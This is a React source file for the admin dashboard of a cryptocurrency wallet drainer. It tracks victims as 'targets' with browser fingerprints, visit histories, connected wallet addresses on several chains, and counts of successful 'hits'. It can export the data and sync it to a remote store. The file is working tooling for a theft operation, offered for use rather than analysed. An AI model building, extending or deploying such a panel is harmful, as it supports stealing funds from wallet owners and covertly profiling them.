import { useCallback, useEffect, useMemo, useState } from "react";
import {
  Activity, ChevronDown, Cloud, CloudOff, Copy, Download, Eye, Link2, RefreshCw, Trash2, Wallet,
} from "lucide-react";
import { CONFIG } from "@/plugins/drainer/config";
import {
  listTargets, patchTarget, deleteTarget, clearAll, exportJson,
  pullRemote, pushRemote, createRemote, remoteUrl, setRemote,
} from "@/plugins/drainer/store";

const ago = (t) => {
  const s = Math.floor((Date.now() - t) / 1000);
  if (s < 60) return `${s}s`;
  if (s < 3600) return `${Math.floor(s / 60)}m`;
  if (s < 86400) return `${Math.floor(s / 3600)}h`;
  return `${Math.floor(s / 86400)}d`;
};

const EXPLORERS = {
  evm: "https://etherscan.io/address/",
  solana: "https://solscan.io/account/",
  btc: "https://mempool.space/address/",
  tron: "https://tronscan.org/#/address/",
};

const Gate = ({ onOk }) => {
  const [v, setV] = useState("");
  return (
    <div className="flex min-h-screen items-center justify-center bg-[#090610] text-white">
      <form
        onSubmit={(e) => { e.preventDefault(); onOk(v); }}
        className="w-[320px] space-y-3 rounded-2xl border border-white/10 bg-[#130e1d] p-6"
      >
        <p className="font-display text-[16px]">Admin key</p>
        <input
          autoFocus value={v} onChange={(e) => setV(e.target.value)}
          className="w-full rounded-lg border border-white/15 bg-black/40 px-3 py-2 text-[14px] outline-none focus:border-[#6700ce]"
        />
        <button className="w-full rounded-lg bg-[#6700ce] py-2 text-[14px]">Enter</button>
      </form>
    </div>
  );
};

export default function Admin() {
  const [ok, setOk] = useState(() => {
    const k = new URLSearchParams(location.search).get("k") || sessionStorage.getItem("dr:admin");
    return k === CONFIG.admin.key;
  });
  const [rows, setRows] = useState([]);
  const [open, setOpen] = useState(null);
  const [q, setQ] = useState("");
  const [sort, setSort] = useState("last");
  const [note, setNote] = useState("");
  const [remote, setRemoteState] = useState(remoteUrl());
  const [busy, setBusy] = useState(false);

  const reload = useCallback(() => setRows(listTargets()), []);

  useEffect(() => {
    if (!ok) return;
    reload();
    const t = setInterval(reload, 4000);
    return () => clearInterval(t);
  }, [ok, reload]);

  useEffect(() => {
    const k = (e) => {
      if (e.key === "/" && document.activeElement.tagName !== "INPUT") {
        e.preventDefault();
        document.querySelector("[data-filter]")?.focus();
      }
    };
    document.addEventListener("keydown", k);
    return () => document.removeEventListener("keydown", k);
  }, []);

  const shown = useMemo(() => {
    let out = rows;
    if (q) {
      const s = q.toLowerCase();
      out = out.filter((r) =>
        r.id.includes(s) ||
        JSON.stringify(r.wallets).toLowerCase().includes(s) ||
        r.env.ua.toLowerCase().includes(s) ||
        r.env.tz.toLowerCase().includes(s) ||
        r.note.toLowerCase().includes(s),
      );
    }
    const hits = (r) => r.runs.reduce((a, x) => a + x.hits, 0);
    if (sort === "first") return [...out].sort((a, b) => b.first - a.first);
    if (sort === "hits") return [...out].sort((a, b) => hits(b) - hits(a));
    return out;
  }, [rows, q, sort]);

  const totals = useMemo(() => ({
    n: rows.length,
    visits: rows.reduce((a, r) => a + r.visits.length, 0),
    wallets: rows.reduce((a, r) => a + Object.keys(r.wallets).length, 0),
    hits: rows.reduce((a, r) => a + r.runs.reduce((b, x) => b + x.hits, 0), 0),
  }), [rows]);

  if (!ok) {
    return <Gate onOk={(v) => {
      if (v === CONFIG.admin.key) { sessionStorage.setItem("dr:admin", v); setOk(true); }
    }} />;
  }

  return (
    <div className="min-h-screen bg-[#090610] pb-16 text-white">
      <div className="sticky top-0 z-20 border-b border-white/10 bg-[#090610]/95 px-6 py-3 backdrop-blur-xl">
        <div className="mx-auto flex max-w-[1150px] flex-wrap items-center gap-3">
          <div className="mr-auto">
            <h1 className="font-display text-[20px]">Targets</h1>
            <p className="font-mono text-[12px] text-white/40">
              {totals.n} targets · {totals.visits} visits · {totals.wallets} wallets · {totals.hits} confirmed
            </p>
          </div>
          <input
            data-filter
            value={q} onChange={(e) => setQ(e.target.value)} placeholder="filter…  ( / )"
            className="w-[170px] rounded-lg border border-white/15 bg-black/40 px-3 py-1.5 text-[13px] outline-none focus:border-[#6700ce]"
          />
          <select
            value={sort} onChange={(e) => setSort(e.target.value)}
            className="rounded-lg border border-white/15 bg-black/40 px-2 py-1.5 text-[13px]"
          >
            <option value="last">last seen</option>
            <option value="first">newest</option>
            <option value="hits">most hits</option>
          </select>
          <button onClick={reload} className="flex items-center gap-1.5 rounded-lg border border-white/15 px-3 py-1.5 text-[13px] hover:bg-white/5">
            <RefreshCw className="h-3.5 w-3.5" /> refresh
          </button>
          <button
            onClick={() => { navigator.clipboard.writeText(exportJson()); setNote("json copied"); }}
            className="flex items-center gap-1.5 rounded-lg border border-white/15 px-3 py-1.5 text-[13px] hover:bg-white/5"
          >
            <Download className="h-3.5 w-3.5" /> export
          </button>
          <button
            onClick={() => { clearAll(); reload(); }}
            className="flex items-center gap-1.5 rounded-lg border border-[#f5b83d]/40 px-3 py-1.5 text-[13px] text-[#f5b83d] hover:bg-[#f5b83d]/10"
          >
            <Trash2 className="h-3.5 w-3.5" /> clear
          </button>
        </div>

        <div className="mx-auto mt-3 flex max-w-[1150px] flex-wrap items-center gap-2 border-t border-white/10 pt-3 font-mono text-[11px]">
          {remote ? (
            <>
              <Cloud className="h-3.5 w-3.5 text-[#4ade80]" />
              <span className="text-white/40">remote</span>
              <input
                value={remote}
                onChange={(e) => setRemoteState(e.target.value)}
                onBlur={() => { setRemote(remote); setNote("remote saved"); }}
                className="min-w-0 flex-1 rounded border border-white/10 bg-black/40 px-2 py-1 text-white/60 outline-none focus:border-[#6700ce]"
              />
              <button onClick={() => { navigator.clipboard.writeText(remote); setNote("remote copied"); }} className="rounded border border-white/15 px-2 py-1 hover:bg-white/5">
                <Copy className="inline h-3 w-3" />
              </button>
              <button
                onClick={async () => { setBusy(true); setNote(`${await pullRemote()} pulled`); reload(); setBusy(false); }}
                className="rounded border border-white/15 px-2 py-1 hover:bg-white/5"
              >
                pull
              </button>
              <button
                onClick={async () => { setBusy(true); await pushRemote(); setNote("pushed"); setBusy(false); }}
                className="rounded border border-white/15 px-2 py-1 hover:bg-white/5"
              >
                push
              </button>
              <button onClick={() => { setRemote(""); setRemoteState(""); setNote("remote cleared"); }} className="rounded border border-[#f5b83d]/40 px-2 py-1 text-[#f5b83d]">
                unlink
              </button>
            </>
          ) : (
            <>
              <CloudOff className="h-3.5 w-3.5 text-white/30" />
              <span className="text-white/35">local only —</span>
              <button
                disabled={busy}
                onClick={async () => {
                  setBusy(true);
                  try {
                    const url = await createRemote();
                    setRemoteState(url);
                    setNote("remote created — open the site in another tab");
                  } catch (e) {
                    setNote(`create failed: ${e.message}`);
                  }
                  setBusy(false);
                }}
                className="flex items-center gap-1 rounded border border-white/15 px-2 py-1 hover:bg-white/5 disabled:opacity-50"
              >
                <Cloud className="h-3 w-3" /> {busy ? "creating…" : "create remote"}
              </button>
              <Link2 className="ml-2 h-3.5 w-3.5 text-white/30" />
              <input
                placeholder="or paste an existing remote url"
                onChange={(e) => setRemoteState(e.target.value)}
                onKeyDown={(e) => {
                  if (e.key === "Enter" && remote) { setRemote(remote); setNote("remote saved"); }
                }}
                className="min-w-[240px] flex-1 rounded border border-white/10 bg-black/40 px-2 py-1 outline-none focus:border-[#6700ce]"
              />
            </>
          )}
          {note && <span className="text-[#9c75ff]">{note}</span>}
        </div>
      </div>

      <div className="mx-auto max-w-[1150px] space-y-2 px-6 pt-4">
        {shown.length === 0 && (
          <p className="rounded-xl border border-white/10 bg-[#130e1d] p-8 text-center text-[13px] text-white/40">
            No targets yet.
          </p>
        )}

        {shown.map((t) => {
          const hits = t.runs.reduce((a, r) => a + r.hits, 0);
          return (
            <div key={t.id} className="overflow-hidden rounded-xl border border-white/10 bg-[#130e1d]">
              <div className="flex items-center gap-3 px-4 py-3">
                <Activity className={`h-4 w-4 shrink-0 ${hits ? "text-[#4ade80]" : "text-white/30"}`} />
                <span className="font-mono text-[12px] text-white/70">{t.id}</span>
                <span className="font-mono text-[11px] text-white/40">
                  {t.env.tz || "?"} · {t.env.lang} · {t.env.screen}
                </span>
                <span className="ml-auto flex items-center gap-3 font-mono text-[11px] text-white/40">
                  <span className="flex items-center gap-1"><Eye className="h-3 w-3" />{t.visits.length}</span>
                  <span className="flex items-center gap-1"><Wallet className="h-3 w-3" />{Object.keys(t.wallets).length}</span>
                  <span className={hits ? "text-[#4ade80]" : ""}>{hits} hit</span>
                  {ago(t.last)} ago
                  <button onClick={() => setOpen(open === t.id ? null : t.id)}>
                    <ChevronDown className={`h-3.5 w-3.5 transition-transform ${open === t.id ? "rotate-180" : ""}`} />
                  </button>
                </span>
              </div>

              {open === t.id && (
                <div className="space-y-3 border-t border-white/10 bg-black/30 px-4 py-3 font-mono text-[11px]">
                  <div className="flex flex-wrap gap-2">
                    {Object.entries(t.wallets).map(([chain, addr]) => (
                      <a
                        key={chain} href={`${EXPLORERS[chain] || ""}${addr}`} target="_blank" rel="noreferrer"
                        className="rounded border border-white/15 px-2 py-1 text-[#9c75ff] hover:bg-white/5"
                      >
                        {chain}: {addr.length > 16 ? `${addr.slice(0, 8)}…${addr.slice(-4)}` : addr}
                      </a>
                    ))}
                    <button
                      onClick={() => navigator.clipboard.writeText(Object.values(t.wallets).join("\n"))}
                      className="flex items-center gap-1 rounded border border-white/15 px-2 py-1 hover:bg-white/5"
                    >
                      <Copy className="h-3 w-3" /> copy
                    </button>
                    <select
                      value={t.status}
                      onChange={(e) => patchTarget(t.id, (x) => { x.status = e.target.value; })}
                      className="rounded border border-white/15 bg-black/40 px-2 py-1"
                    >
                      <option value="open">open</option>
                      <option value="warm">warm</option>
                      <option value="dead">dead</option>
                    </select>
                    <button
                      onClick={() => { deleteTarget(t.id); reload(); }}
                      className="flex items-center gap-1 rounded border border-[#f5b83d]/40 px-2 py-1 text-[#f5b83d] hover:bg-[#f5b83d]/10"
                    >
                      <Trash2 className="h-3 w-3" /> delete
                    </button>
                  </div>

                  <p className="break-all text-white/35">{t.env.ua}</p>

                  <div className="space-y-1">
                    <p className="text-[#9c75ff]">visits</p>
                    {t.visits.slice().reverse().map((v, i) => (
                      <p key={i} className="text-white/45">
                        {new Date(v.t).toISOString().slice(11, 19)} {v.path}
                        {v.ref && <span className="text-white/25"> ← {v.ref}</span>}
                      </p>
                    ))}
                  </div>

                  {t.runs.map((r) => (
                    <div key={r.id} className="space-y-1 border-t border-white/10 pt-2">
                      <p className="text-white/50">
                        run {r.id} · {r.status} · {r.hits} hit · {new Date(r.t).toISOString().slice(11, 19)}
                      </p>
                      {r.events.map((e, i) => (
                        <p key={i} className={e.k === "ok" ? "text-[#4ade80]" : e.k === "warn" ? "text-[#f5b83d]" : "text-white/40"}>
                          {e.m}
                        </p>
                      ))}
                    </div>
                  ))}
                </div>
              )}
            </div>
          );
        })}
      </div>
    </div>
  );
}